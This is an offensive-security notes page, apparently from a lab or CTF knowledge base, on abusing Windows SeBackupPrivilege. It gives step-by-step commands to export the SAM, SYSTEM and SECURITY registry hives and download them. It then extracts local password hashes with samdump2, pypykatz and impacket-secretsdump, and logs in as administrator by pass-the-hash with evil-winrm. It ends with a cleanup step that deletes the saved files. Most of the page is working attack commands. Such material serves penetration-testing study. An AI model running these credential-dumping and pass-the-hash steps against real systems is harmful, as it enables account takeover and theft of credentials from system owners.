---
description: Abuse SeBackupPrivilege to export SAM and SYSTEM registry hives and extract local Windows hashes.
icon: floppy-disk
tags:
  - sebackupprivilege
  - sam-dump
  - registry-hives
  - pass-the-hash
  - windows-privilege-escalation
layout:
  tags:
    visible: false
---

# SeBackupPrivilege

`SeBackupPrivilege` allows protected files to be read in a backup context. In a lab, this privilege can be used to copy `SAM` and `SYSTEM`, then extract local account hashes offline.

## Detection

```powershell
whoami /priv
```

<figure><img src="../../.gitbook/assets/image (2712).png" alt="SeBackupPrivilege shown in whoami /priv"><figcaption></figcaption></figure>

## Load the Modules

{% embed url="https://github.com/giuliano108/SeBackupPrivilege" %}

```powershell
upload SeBackupPrivilegeCmdLets.dll
upload SeBackupPrivilegeUtils.dll
Import-Module ./SeBackupPrivilegeCmdLets.dll
Import-Module ./SeBackupPrivilegeUtils.dll
```

<figure><img src="../../.gitbook/assets/image (2713).png" alt="SeBackupPrivilege modules loaded"><figcaption></figcaption></figure>

## Export SAM and SYSTEM

```cmd
reg save HKLM\SAM sam
reg save HKLM\SYSTEM system
```

<figure><img src="../../.gitbook/assets/image (2715).png" alt="Exporting SAM and SYSTEM registry hives"><figcaption></figcaption></figure>

Download the files:

```powershell
download sam
download system
```

<figure><img src="../../.gitbook/assets/image (2716).png" alt="Downloading exported registry hives"><figcaption></figcaption></figure>

## Extract Hashes

```bash
samdump2 system sam
```

<figure><img src="../../.gitbook/assets/image (2718).png" alt="Hash extraction with samdump2"><figcaption></figcaption></figure>

Alternative:

```bash
pypykatz registry system --sam sam
```

<figure><img src="../../.gitbook/assets/image (2717).png" alt="Hash extraction with pypykatz"><figcaption></figcaption></figure>

## Validate with Pass-the-Hash

```bash
evil-winrm -i 10.10.11.35 -u administrator -H 2b87e7c93a3e8a0ea4a581937016f341
```

<figure><img src="../../.gitbook/assets/{97029CC7-1C0D-4857-984D-5B10A40D1DD8}.png" alt="Pass-the-Hash validation with Evil-WinRM"><figcaption></figcaption></figure>

## Key Points

* `SeBackupPrivilege` is sensitive even without direct local administrator group membership.
* Export `SECURITY` too when you want LSA secrets or cached domain material.
* Monitor registry hive exports and access to protected system files.

## Impacket Extraction

Impacket can parse the saved hives offline:

```cmd
reg save HKLM\SAM C:\Windows\Temp\sam.save
reg save HKLM\SYSTEM C:\Windows\Temp\system.save
reg save HKLM\SECURITY C:\Windows\Temp\security.save
```

```bash
impacket-secretsdump -sam sam.save -system system.save -security security.save LOCAL
```

## Cleanup

```cmd
del C:\Windows\Temp\sam.save
del C:\Windows\Temp\system.save
del C:\Windows\Temp\security.save
```
